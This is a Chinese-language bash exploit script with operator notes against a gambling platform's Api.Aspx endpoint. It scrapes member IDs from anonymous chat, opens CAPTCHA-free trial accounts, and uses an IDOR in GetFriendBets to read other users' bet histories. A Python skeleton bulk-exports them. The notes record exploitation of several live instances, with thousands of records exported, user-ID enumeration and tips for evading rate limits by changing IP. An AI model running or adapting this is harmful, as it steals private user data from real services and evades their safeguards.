# NewPk10 系 Api.Aspx：匿名聊天导出会员ID/盈亏 + 试玩会话 GetFriendBets UserId 越权读他人注单（IDOR），ToPage 批量导出
# 前置：https://<HOST>[:PORT]/NewPk10/Api.Aspx（ASP.NET 单入口，action 走 ac=）；HTTPS 自签 verify=False
# 会话：Cid 走 URL query，必须与开号时 User-Agent 逐字节一致（Cid+UA 双因子）；Cookie 非必需
set -u
HOST="${1:-https://<HOST>:<PORT>}"
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36}"
API="$HOST/NewPk10/Api.Aspx"; SLP=3

echo "=== [1] 匿名房间列表（无 Cid/无 Cookie） ==="
curl -k -s -A "$UA" "$API?ac=GetChatList"; echo; sleep $SLP
echo "=== [2] 匿名聊天体（真实 UserId/昵称/VIP/OrderData 盈亏） ==="
curl -k -s -A "$UA" "$API?ac=GetChatRoom&RoomId=1"; echo; sleep $SLP
echo "=== [3] 零凭据开试玩号取 Cid（或用存量 Cid） ==="
R=$(curl -k -s -A "$UA" "$API?ac=UserRegisterTest&pass=Test123456"); echo "$R"
CID=$(echo "$R" | sed -n 's/.*"Cid":"\([^"]*\)".*/\1/p')
[ -z "$CID" ] && { echo "[!] 未拿到 Cid：人机验证/限频 → 换出口 IP 或用存量 Cid"; exit 1; }; sleep $SLP
echo "=== [4] 会话自检 ==="
curl -k -s -A "$UA" "$API?ac=GetUserInfo&Cid=$CID"; echo; sleep $SLP
TARGET_UID="${2:-<聊天泄露的他人UserId>}"
echo "=== [5] 核心利用：本人会话读他人全量注单 ==="
curl -k -s -A "$UA" "$API?ac=GetFriendBets&Cid=$CID&UserId=$TARGET_UID"; echo; sleep $SLP
echo "=== [6] 阴性 a：不带 Cid ==="
curl -k -s -A "$UA" "$API?ac=GetFriendBets&UserId=$TARGET_UID"; echo; sleep $SLP
echo "=== [7] 阴性 b：伪造 Cid ==="
curl -k -s -A "$UA" "$API?ac=GetFriendBets&UserId=$TARGET_UID&Cid=<REDACTED>cafe1234"; echo

# 判据：
# 成立 = [5] 返回 {"Status":0,"Total":N,"TotalPage":M,"BetList":[{Id,LotteryId,BetId,BetGame,BetName,BetText,Multiples,Status,BetTime}]}
#        且 BetList 属 TARGET_UID（非自己），同时 [6][7] 均为 {"Status":1,"Message":"请先登录!"}
# 易误判 = {"Status":3,"Message":"Ta的投注记录未公开!"} / Total:0 → 受害者展示开关，不是鉴权，换 UserId 即出
# 分页：GetFriendBets 认 ToPage（15~20 条/页），GetChatRoom 只认 MinId 游标（Page/ToPage/PageSize 无效）
# 失败：全"请先登录!" → Cid 过期/UA 不一致/Cid 放 Cookie/注册限频（换 IP、≥3s、复用存量会话）

# Python 批量导出骨架：
# S=requests.Session(); S.headers["User-Agent"]=UA
# cid=S.get(BASE,params={"ac":"UserRegisterTest","pass":"Test123456"},verify=False).json()["Cid"]
# def pull(u):
#     j=S.get(BASE,params={"ac":"GetFriendBets","Cid":cid,"UserId":u},verify=False).json()
#     rows=[]
#     for p in range(1,int(j.get("TotalPage") or 1)+1):
#         rows+=S.get(BASE,params={"ac":"GetFriendBets","Cid":cid,"UserId":u,"ToPage":p},verify=False).json().get("BetList") or []
#         time.sleep(0.15)
#     return rows

# ===== 实测 A：:8175「2028娱乐」独立会员库（2026-11-08，finding#25，已实际利用） =====
# GetChatList → 7 房间；GetChatRoom&RoomId=1&MinId=7737504 → {"Total":12204,...} 去重 335 个真实会员
# 存量会话 GetUserInfo&Cid=<REDACTED> → {"UserId":904111,"Category":4,"Balance":"2000.00"}
# GetFriendBets&UserId=647177 → {"Status":0,"Total":495,"TotalPage":25,...}
# 335 探测：可读 176（Total 最高 10420/8807/4584/4453）、Status:3「未公开」117；ToPage=1..60 → 4800 条唯一注单 / 1,345,420 字节
# ===== 实测 B：同模板其它实例 =====
# :8443 独立用户库（UserId 段约 72 万）：UserId=329755 → {"Status":0,"Total":403,"TotalPage":21}
# :8123：匿名聊天 58,061 条（21,335 条带 OrderData）；503 会员中 245 可读（单人最高 31,217 条）；Top40 导出 209,485 条 / 60 MB
# :8126：试玩 Cid 遍历 367000-369999 → 166 用户 32,963 条注单全量导出

# ===== 实测 C：同 IP 新入口 :8017 / :8018 / :8019 / :8182（2026-11-08 08:49–08:57，finding#27） =====
# 四站均为独立会员库，一次 UserRegisterTest 即开 Category=4 试玩号并返回可用 Cid
# :8018 开号  GET ...?ac=UserRegisterTest&pass=<任意>
#   → {"Status":0,"LoginName":"Guset_700333","LoginPass":"...","UserId":700333,"Cid":"5f2a...","Message":"恭喜您，注册成功!"}
#   〔对照〕同一时刻 ac=UserLogin → {"Status":5,...,"请先完成人机验证"}  ← 注册分支未挂网易易盾
# :8018 GetUserInfo&Cid=...  → {"UserId":700333,"UserNick":"试玩会员(700333)","Avatar":"avatar_4.png","Category":4,"Balance":"2000.00","FastKey":"..."}
# :8018 GetFriendBets&UserId=94683   → {"Status":0,"Total":25959,"TotalPage":1298}   ← 澳洲幸运5 定位胆
#        UserId=517616 → Total:2034 ； UserId=228031 → Total:1403
#        UserId=37527  → {"Status":3,"Message":"Ta的投注记录未公开!"}   ← 阴性对照：开关正常拦，证明前者=真实他人数据
# :8017 UserId=184952 → Total:11645/583p ；161339 → 1975 ；117971 → Status:3（阴性）  ※品牌=凤凰，聊天房2 匿名 235,496 条
# :8019 UserId=286934 → Total:353/18p（腾讯分分彩 定位胆）                            ※品牌=2828彩票
# :8182 UserId=178348 → Total:5090/255p ；142071 → 1875 ；181853 → 285              ※品牌=626寓乐
# :8018 品牌=49娱乐（第 3 入口）

# ===== 写侧修正（覆盖旧结论「写侧对试玩号全封」，此处有可用写原语）=====
# 可用：ac=UserSetAvatar&Cid=<Cid>&Avatar=avatar_35.png → {"Status":0,"Message":"成功设置头像!"}
#       随后 ac=GetUserInfo 回读 "Avatar":"avatar_35.png" → 零凭据账户可写并持久化本人对象（:8017/:8018/:8019/:8182 四站全成功）
#       → 后续可拿 avatar 文件名做上传/路径猜测的锚点，也可用于「可写性」定级
# 被拦：ac=SendChatRoom&Cid=<Cid>&RoomId=1&ChatText=<MARKER>&Type=1 → {"Status":3,"Message":"[error]试玩账号禁止发言!"}
#       公开房 GetChatRoom 回读 MARKER 命中 0 次 → 本入口无公共页写原语（不构成存储型 XSS/钓鱼链）

# ===== 其余阴性边界（试玩账号，别浪费时间） =====
# SubmitOpinion「请勿发布非法内容」；UserSign「试玩会员不允许参与此活动」
# GetLedgerList/GetOtherList/GetPointList/GetYebTransferLog → Status:100；GetOtherMoney/GetTeamUserData → Status:2
# GetRecBanks/GetYebData →「试玩账号不允许」；GetUserSafe 传任意 UserId 仍只回本人（无 PII 越权）
# 注册配额：同出口 IP 每日试玩名额有限，用尽报「操作过于频繁」→ 复用存量 Cid 或换出口 IP